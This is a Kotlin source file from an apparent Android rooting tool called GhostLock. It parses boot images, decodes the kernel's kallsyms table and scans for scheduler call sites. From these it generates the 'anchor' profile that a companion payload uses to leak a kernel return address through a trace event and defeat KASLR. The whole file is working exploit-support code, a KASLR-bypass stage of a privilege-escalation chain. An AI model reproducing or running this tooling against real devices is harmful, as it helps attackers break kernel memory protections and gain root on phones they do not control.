package com.ankitrawatgit.iqoo9rootghostlock

import java.io.IOException
import java.io.InputStream
import java.io.PushbackInputStream

/**
 * Builds the tracefs profile (`.conf`) the payload reads at runtime.
 *
 * The payload leaks a kernel return address through the
 * `sched_blocked_reason` trace event and recovers the KASLR slide with
 * `base = caller - anchor`. The anchor is the link-time address of the
 * instruction right after a `bl` whose callee belongs to the schedule
 * family, so the generator has to know, for the kernel that is actually
 * running:
 *
 *  - the link-time addresses of those callees (from the embedded kallsyms
 *    table of the boot image), and
 *  - every `bl` in `.text` that targets one of them.
 *
 * That is what this file does: parse the Android boot image, decode
 * kallsyms in memory, scan for `bl`, emit `anchor=` lines.
 *
 * The "dynamic" mode needs no boot image at all: it reads the live
 * `_stext` out of `/proc/kallsyms` and writes a profile with a single
 * `stext=` entry, which the payload commits directly.
 *
 * Note on the kallsyms format: a symbol record is a length byte followed
 * by that many *tokens*, and the token table contains type-prefixed
 * entries (`"T"`, `"t__"`, `"tp"`), so the type is the first character of
 * the expansion rather than a raw byte of its own. Treating it as a raw
 * byte silently loses the leading characters of names such as
 * `__schedule`, which is exactly what the callee list above needs.
 */
object BootImageAnalyzer {

    /** A profile ready to be written to disk and staged for the payload. */
    data class TracefsProfile(
        val text: String,
        val symbolCount: Int,
        val anchorCount: Int,
        val textBase: Long,
        val banner: String?,
        val calleeCount: Int,
        val mode: String,
    )

    private const val MAX_ANCHORS = 8192

    /**
     * Link-time kernel text base (`KIMAGE_TEXT_BASE`): the address a
     * committed slide is computed against, and on this family the address
     * `_text` links at.
     */
    private val KIMAGE_TEXT_BASE: Long = 0xffffffc008000000UL.toLong()

    /** `BL` immediate: opcode 100101 in the top six bits. */
    private const val BL_MASK = 0xFC000000L
    private const val BL_OPCODE = 0x94000000L

    /**
     * Callees whose call sites the leaked `caller` word can point back to.
     * The scheduler family covers every path that can block a task, which is
     * what `sched_blocked_reason` reports.
     */
    private val CALLEE_NAMES = listOf(
        "__schedule",
        "schedule",
        "schedule_preempt_disabled",
        "schedule_debug",
        "schedule_idle",
        "schedule_tail",
        "preempt_schedule",
        "preempt_schedule_common",
        "preempt_schedule_notrace",
        "preempt_schedule_irq",
        "preempt_schedule_late",
        "__schedule_bug",
        "io_schedule",
        "io_schedule_timeout",
        "__cond_resched",
        "_cond_resched",
        "cond_resched",
        "schedule_timeout",
        "schedule_timeout_interruptible",
        "schedule_timeout_uninterruptible",
        "schedule_timeout_killable",
        "wait_for_vfork_done",
        "worker_thread",
        "do_wait_for_common",
        "call_usermodehelper_exec_work",
        "pipe_write",
        "pipe_read",
        "generic_file_splice_read",
    )

    private val BOOT_MAGIC = "ANDROID!".toByteArray(Charsets.US_ASCII)
    private val IMAGE_MAGIC = byteArrayOf(
        'A'.code.toByte(), 'R'.code.toByte(), 'M'.code.toByte(), 0x64,
    )
    private val LINUX_VERSION = "Linux version ".toByteArray(Charsets.US_ASCII)
    private val whitespaceRegex = Regex("\\s+")

    // ---------------------------------------------------------------------
    // boot.img
    // ---------------------------------------------------------------------

    @Throws(IOException::class)
    fun analyzeBootImage(source: InputStream): TracefsProfile {
        val stream = if (source is PushbackInputStream) {
            source
        } else {
            PushbackInputStream(source, 16384)
        }
        val head = ByteArray(4096)
        val headRead = readFully(stream, head)
        if (headRead < 44 || !regionEquals(head, 0, BOOT_MAGIC)) {
            throw IOException("not an Android boot image (missing ANDROID! magic)")
        }
        val kernelSize = u32(head, 8)
        val headerVersion = u32(head, 40).toInt()
        val pageSize = if (headerVersion >= 3) {
            // v3/v4 dropped the field: always one page.
            4096
        } else {
            u32(head, 36).toInt().takeIf { it in 512..65536 } ?: 4096
        }
        if (kernelSize <= 0 || kernelSize > 256L * 1024 * 1024) {
            throw IOException("implausible kernel size $kernelSize")
        }
        if (pageSize > headRead) {
            skipFully(stream, pageSize - headRead)
        } else if (pageSize < headRead) {
            // The header read ran past the page boundary: hand the kernel
            // bytes back before reading the image itself.
            stream.unread(head, pageSize, headRead - pageSize)
        }
        val image = ByteArray(kernelSize.toInt())
        if (readFully(stream, image) != image.size) {
            throw IOException("truncated kernel image (wanted ${image.size} bytes)")
        }
        if (!regionEquals(image, 0x38, IMAGE_MAGIC)) {
            throw IOException("kernel is not a raw ARM64 Image (compressed?)")
        }
        return analyzeImage(image, "boot.img")
    }

    // ---------------------------------------------------------------------
    // /proc/kallsyms (dynamic mode, no boot image)
    // ---------------------------------------------------------------------

    @Throws(IOException::class)
    fun analyzeKallsyms(dump: String): TracefsProfile {
        var stext: Long? = null
        var banner: String? = null
        for (line in dump.lineSequence()) {
            val parts = line.trim().split(whitespaceRegex)
            if (parts.size >= 3 && (parts[2] == "_stext" || parts[2] == "stext")) {
                val value = parts[0].toLongOrNull(16)
                if (value != null && value != 0L) stext = value
            }
            if (banner == null && line.contains("Linux version ")) {
                banner = line.substringAfter("Linux version ").take(160).trim()
            }
        }
        val address = stext
            ?: throw IOException("/proc/kallsyms did not expose _stext (kptr_restrict?)")
        if (address < KIMAGE_TEXT_BASE) {
            throw IOException("_stext $address is below the kernel text window")
        }
        if ((address - KIMAGE_TEXT_BASE) and 0x7fffL != 0L) {
            throw IOException("_stext $address is not slide aligned")
        }
        val text = buildString {
            append("# GhostLock tracefs profile (dynamic mode)\n")
            append("# source: /proc/kallsyms\n")
            append("event_id=any\n")
            append("stext=0x").append(String.format("%x", address)).append('\n')
        }
        return TracefsProfile(
            text = text,
            symbolCount = 0,
            anchorCount = 0,
            textBase = KIMAGE_TEXT_BASE,
            banner = banner,
            calleeCount = 0,
            mode = "dynamic",
        )
    }

    // ---------------------------------------------------------------------
    // kallsyms + call-site scan
    // ---------------------------------------------------------------------

    private fun analyzeImage(image: ByteArray, source: String): TracefsProfile {
        val tokens = findTokenTable(image)
            ?: throw IOException("kallsyms token table not found in $source")
        val markers = findMarkers(image, tokens.start)
            ?: throw IOException("kallsyms markers not found in $source")

        val count = findSymbolCount(image, markers, tokens)
            ?: throw IOException("kallsyms symbol count not resolved in $source")
        val relativeBase = findRelativeBase(image, count.numPos, count.count)
            ?: throw IOException("kallsyms relative base not found in $source")

        val symbols = decodeSymbols(
            image,
            relativeBase.position - 4 * count.count,
            count.namesStart,
            count.namesEnd,
            count.count,
            relativeBase.value,
            tokens,
        )

        val byName = HashMap<String, Long>(symbols.size * 2)
        // Kernel addresses are negative as signed longs, so the running
        // maximum has to start below every possible value.
        var textEnd = Long.MIN_VALUE
        var textSymbols = 0
        for (symbol in symbols) {
            if (!byName.containsKey(symbol.name)) byName[symbol.name] = symbol.address
            if ((symbol.type == 'T' || symbol.type == 't') && symbol.address > textEnd) {
                textEnd = symbol.address
                textSymbols++
            }
        }

        // Anchors are relative to the kallsyms base: that is the address the
        // payload subtracts from (`KIMAGE_TEXT_BASE`), so `caller - anchor`
        // comes out as `KIMAGE_TEXT_BASE + slide` no matter where `_text`
        // itself links.
        val textBase = relativeBase.value
        val callees = CALLEE_NAMES.mapNotNull { byName[it] }.toHashSet()
        if (textSymbols == 0) throw IOException("no text symbols decoded")
        if (callees.isEmpty()) throw IOException("no schedule-family symbols resolved")

        val anchors = scanCallSites(image, textBase, relativeBase.value, textEnd, callees)
        if (anchors.isEmpty()) throw IOException(
            "no schedule call sites found in .text " +
                "(textBase=${hex(textBase)} textEnd=${hex(textEnd)} " +
                "relativeBase=${hex(relativeBase.value)} " +
                "startFile=${textBase - relativeBase.value} " +
                "imageSize=${image.size} callees=${callees.size} textSymbols=$textSymbols " +
                "sample=${callees.take(3).joinToString { hex(it) }})",
        )

        val banner = findBanner(image)
        val profile = renderProfile(anchors, textBase, banner, source, symbols.size, callees.size)
        return TracefsProfile(
            text = profile,
            symbolCount = symbols.size,
            anchorCount = anchors.size,
            textBase = textBase,
            banner = banner,
            calleeCount = callees.size,
            mode = "boot.img",
        )
    }

    private fun scanCallSites(
        image: ByteArray,
        textBase: Long,
        relativeBase: Long,
        textEnd: Long,
        callees: Set<Long>,
    ): List<Long> {
        val startFile = (textBase - relativeBase).coerceAtLeast(0L).toInt()
        val endFile = minOf(
            image.size - 4,
            (textEnd + 0x40000L - relativeBase).toInt().coerceAtLeast(startFile),
        )
        val anchors = ArrayList<Long>(4096)
        var offset = startFile
        while (offset <= endFile) {
            val word = u32(image, offset)
            if (word and BL_MASK == BL_OPCODE) {
                var immediate = word and 0x03FFFFFFL
                if (immediate >= 0x02000000L) immediate -= 0x04000000L
                val target = relativeBase + offset + (immediate shl 2)
                if (target in callees) {
                    // Return address of the call, relative to the link-time
                    // text base: the payload subtracts it from the leaked
                    // caller to get `base = KIMAGE_TEXT_BASE + slide`.
                    anchors.add(relativeBase + offset + 4 - textBase)
                }
            }
            offset += 4
        }
        return capAnchors(anchors)
    }

    /**
     * More anchors than the payload can hold: keep the discriminating ones
     * first. An anchor whose low 16 bits occur only once pins the slide on
     * its own; duplicated low halves still work, they just need the payload's
     * multi-event confirmation, so they fill the remaining slots.
     */
    private fun capAnchors(anchors: List<Long>): List<Long> {
        if (anchors.size <= MAX_ANCHORS) return anchors
        val counts = HashMap<Long, Int>(anchors.size * 2)
        for (anchor in anchors) {
            val low = anchor and 0xffffL
            counts[low] = (counts[low] ?: 0) + 1
        }
        val unique = anchors.filter { (counts[it and 0xffffL] ?: 0) == 1 }
        val rest = anchors.filter { (counts[it and 0xffffL] ?: 0) != 1 }
        return (unique + rest).take(MAX_ANCHORS)
    }

    private fun renderProfile(
        anchors: List<Long>,
        textBase: Long,
        banner: String?,
        source: String,
        symbolCount: Int,
        calleeCount: Int,
    ): String = buildString {
        append("# GhostLock tracefs profile\n")
        append("# generated from ").append(source)
        if (banner != null) append(" (").append(banner).append(')')
        append('\n')
        append("# symbols=").append(symbolCount)
        append(" callees=").append(calleeCount)
        append(" anchors=").append(anchors.size).append('\n')
        // The event id is a runtime property of the running kernel, so accept
        // whatever the tracefs id file reports.
        append("event_id=any\n")
        append("kimage_text_base=0x").append(String.format("%x", textBase)).append('\n')
        append("max_offset=0x20000000000\n")
        append("strip_pac=1\n")
        for (anchor in anchors) {
            append("anchor=0x").append(String.format("%x", anchor)).append('\n')
        }
    }

    private fun findBanner(image: ByteArray): String? {
        var from = 0
        while (from < image.size) {
            val at = indexOf(image, LINUX_VERSION, from)
            if (at < 0) return null
            var end = at
            val limit = minOf(image.size, at + 200)
            while (end < limit && image[end] != 0.toByte()) end++
            val raw = String(image, at, end - at, Charsets.US_ASCII)
            // Skip the ones carrying a format specifier: those are template
            // fragments, not the banner.
            if (!raw.substring(0, minOf(30, raw.length)).contains('%')) return raw
            from = at + 1
        }
        return null
    }

    private data class TokenTable(val start: Int, val strings: Array<ByteArray>) {
        override fun equals(other: Any?): Boolean = this === other
        override fun hashCode(): Int = System.identityHashCode(this)
    }

    private data class ValidatedTokenIndex(val base: Int, val values: IntArray)

    /**
     * `kallsyms_token_index` is the only table findable cheaply: entry 0 is
     * always 0 and entry 1 is the length of the first token plus one, i.e.
     * below 256. That gives three byte tests per even offset, and the full
     * validation only runs on survivors.
     */
    private fun findTokenTable(image: ByteArray): TokenTable? {
        val limit = image.size - 4
        var position = 0
        while (position < limit) {
            if (image[position] == 0.toByte() &&
                image[position + 1] == 0.toByte() &&
                image[position + 3] == 0.toByte()
            ) {
                validateTokenIndex(image, position)?.let { validated ->
                    return TokenTable(validated.base, buildTokens(image, validated))
                }
            }
            position += 2
        }
        return null
    }

    private fun buildTokens(image: ByteArray, validated: ValidatedTokenIndex): Array<ByteArray> {
        val base = validated.base
        val values = validated.values
        val limit = minOf(image.size, base + values[255] + 64)
        return Array(256) { token ->
            var start = base + values[token]
            if (start >= limit) return@Array ByteArray(0)
            var end = start
            while (end < limit && image[end] != 0.toByte()) end++
            image.copyOfRange(start, end)
        }
    }

    private fun validateTokenIndex(image: ByteArray, position: Int): ValidatedTokenIndex? {
        if (position + 512 > image.size) return null
        val values = IntArray(256)
        for (i in 0 until 256) {
            values[i] = (image[position + 2 * i].toInt() and 0xff) or
                ((image[position + 2 * i + 1].toInt() and 0xff) shl 8)
        }
        if (values[0] != 0) return null
        var rising = 0
        var total = 0
        for (i in 1 until 256) {
            val delta = values[i] - values[i - 1]
            if (delta < 0 || delta > 64) return null
            if (delta > 0) rising++
            total += delta
        }
        if (values[255] > 8192 || rising < 200 || total < 500) return null

        for (lastLength in 1..64) {
            val base = position - values[255] - lastLength
            if (base < 0) break
            var ok = true
            for (i in 0 until 256) {
                val at = base + values[i]
                if (at >= position || at < 0) {
                    ok = false
                    break
                }
                var end = at
                while (end < position && image[end] != 0.toByte()) end++
                if (end >= position) {
                    ok = false
                    break
                }
                if (i < 255 && base + values[i + 1] != end + 1) {
                    ok = false
                    break
                }
            }
            if (ok) return ValidatedTokenIndex(base, values)
        }
        return null
    }

    private data class Markers(val start: Int, val blocks: Int)

    /**
     * `kallsyms_markers` holds one offset per 256 symbols, strictly
     * increasing, starting at zero. Up to seven zero padding bytes may sit
     * between it and the token table, so several endings are tried.
     */
    private fun findMarkers(image: ByteArray, tokenStart: Int): Markers? {
        for (back in intArrayOf(0, 4, 8, 12)) {
            val end = tokenStart - back
            if (end < 8 || end % 4 != 0) continue
            if (back != 0 && u32(image, end) != 0L) continue
            val sequence = ArrayList<Long>(1024)
            var position = end
            while (position >= 4) {
                val value = u32(image, position - 4)
                if (sequence.isNotEmpty() && value >= sequence[sequence.size - 1]) break
                sequence.add(value)
                position -= 4
                if (value == 0L) break
            }
            if (sequence.size >= 4 &&
                sequence[sequence.size - 1] == 0L &&
                (0 until sequence.size - 1).all { sequence[it] > sequence[it + 1] }
            ) {
                return Markers(position, sequence.size)
            }
        }
        return null
    }

    private data class SymbolCount(
        val count: Int,
        val namesStart: Int,
        val namesEnd: Int,
        val numPos: Int,
    )

    /**
     * `kallsyms_num_syms` sits in the gap between the offsets table and the
     * name block: any u32 inside the block-count range the markers imply,
     * whose following bytes really decode to that many names.
     */
    private fun findSymbolCount(
        image: ByteArray,
        markers: Markers,
        tokens: TokenTable,
    ): SymbolCount? {
        val low = 256L * (markers.blocks - 1)
        val high = 256L * markers.blocks
        var regionStart = (markers.start - 12 * 1024 * 1024).coerceAtLeast(0)
        regionStart -= regionStart % 4
        var position = regionStart
        while (position < markers.start) {
            val value = u32(image, position)
            if (value > low && value <= high) {
                val wanted = value.toInt()
                val aligned = (position + 4 + 7) and 7.inv()
                for (namesStart in intArrayOf(aligned, position + 4)) {
                    var namesEnd = markers.start
                    val floor = markers.start - 8
                    while (namesEnd > namesStart && namesEnd >= floor) {
                        if (walkNames(image, namesStart, namesEnd) == wanted &&
                            decodeNames(image, namesStart, namesEnd, tokens).size == wanted
                        ) {
                            return SymbolCount(wanted, namesStart, namesEnd, position)
                        }
                        namesEnd--
                    }
                }
            }
            position += 4
        }
        return null
    }

    /** Number of length-prefixed records in `[start, end)`, or -1. */
    private fun walkNames(image: ByteArray, start: Int, end: Int): Int {
        var position = start
        var count = 0
        while (position < end) {
            val length = image[position].toInt() and 0xff
            if (length == 0 || position + 1 + length > end) return -1
            position += 1 + length
            count++
        }
        return if (position == end) count else -1
    }

    private data class Symbol(val name: String, val type: Char, val address: Long)

    /**
     * Expands a name block. Every byte of a record is a token index; the
     * first character of the expansion is the symbol type.
     */
    private fun decodeNames(
        image: ByteArray,
        start: Int,
        end: Int,
        tokens: TokenTable,
    ): List<Pair<Char, String>> {
        val out = ArrayList<Pair<Char, String>>(1024)
        val scratch = StringBuilder()
        var position = start
        while (position < end) {
            val length = image[position].toInt() and 0xff
            if (length == 0 || position + 1 + length > end) return emptyList()
            position++
            scratch.setLength(0)
            for (index in 0 until length) {
                val token = tokens.strings[image[position + index].toInt() and 0xff]
                scratch.append(String(token, Charsets.US_ASCII))
            }
            position += length
            if (scratch.isEmpty()) return emptyList()
            out.add(scratch[0] to scratch.substring(1))
        }
        if (position != end) return emptyList()
        return out
    }

    private fun decodeSymbols(
        image: ByteArray,
        offsetsStart: Int,
        namesStart: Int,
        namesEnd: Int,
        count: Int,
        relativeBase: Long,
        tokens: TokenTable,
    ): List<Symbol> {
        if (offsetsStart < 0 || offsetsStart + 4 * count > image.size) {
            throw IOException("kallsyms offsets out of range")
        }
        val decoded = decodeNames(image, namesStart, namesEnd, tokens)
        if (decoded.size != count) {
            throw IOException("kallsyms name table mismatch (${decoded.size} != $count)")
        }
        val symbols = ArrayList<Symbol>(count)
        for (i in 0 until count) {
            val position = offsetsStart + 4 * i
            val raw = (image[position].toInt() and 0xff) or
                ((image[position + 1].toInt() and 0xff) shl 8) or
                ((image[position + 2].toInt() and 0xff) shl 16) or
                (image[position + 3].toInt() shl 24)
            val offset = raw.toLong()
            val address = if (offset >= 0) relativeBase + offset else relativeBase - 1 - offset
            val (type, name) = decoded[i]
            symbols.add(Symbol(name, type, address))
        }
        return symbols
    }

    private data class RelativeBase(val position: Int, val value: Long)

    private fun findRelativeBase(image: ByteArray, numPos: Int, numSyms: Int): RelativeBase? {
        if (numPos < 8 || numSyms <= 0) return null
        for (position in intArrayOf(numPos - 8, (numPos - numPos % 8) - 8)) {
            if (position < 8 || position + 8 > image.size) continue
            val value = u64(image, position)
            if (value >= 0xFFFF000000000000UL.toLong() && value and 0xFFFFFL == 0L) {
                return RelativeBase(position, value)
            }
        }
        return null
    }

    // ---------------------------------------------------------------------
    // byte helpers
    // ---------------------------------------------------------------------

    /** Unsigned hex, because `toString(16)` renders kernel addresses as negative. */
    private fun hex(value: Long): String = String.format("%016x", value)

    private fun u32(image: ByteArray, position: Int): Long =
        (image[position].toLong() and 0xff) or
            ((image[position + 1].toLong() and 0xff) shl 8) or
            ((image[position + 2].toLong() and 0xff) shl 16) or
            ((image[position + 3].toLong() and 0xff) shl 24)

    private fun u64(image: ByteArray, position: Int): Long =
        u32(image, position) or (u32(image, position + 4) shl 32)

    private fun regionEquals(image: ByteArray, position: Int, expected: ByteArray): Boolean {
        if (position + expected.size > image.size) return false
        for (i in expected.indices) {
            if (image[position + i] != expected[i]) return false
        }
        return true
    }

    private fun indexOf(image: ByteArray, needle: ByteArray, from: Int): Int {
        val last = image.size - needle.size
        var position = from.coerceAtLeast(0)
        while (position <= last) {
            var matched = true
            for (i in needle.indices) {
                if (image[position + i] != needle[i]) {
                    matched = false
                    break
                }
            }
            if (matched) return position
            position++
        }
        return -1
    }

    private fun readFully(stream: InputStream, target: ByteArray): Int {
        var read = 0
        while (read < target.size) {
            val count = stream.read(target, read, target.size - read)
            if (count <= 0) break
            read += count
        }
        return read
    }

    private fun skipFully(stream: InputStream, amount: Int) {
        var remaining = amount
        val buffer = ByteArray(8192)
        while (remaining > 0) {
            val count = stream.read(buffer, 0, minOf(buffer.size, remaining))
            if (count <= 0) throw IOException("truncated boot image")
            remaining -= count
        }
    }
}
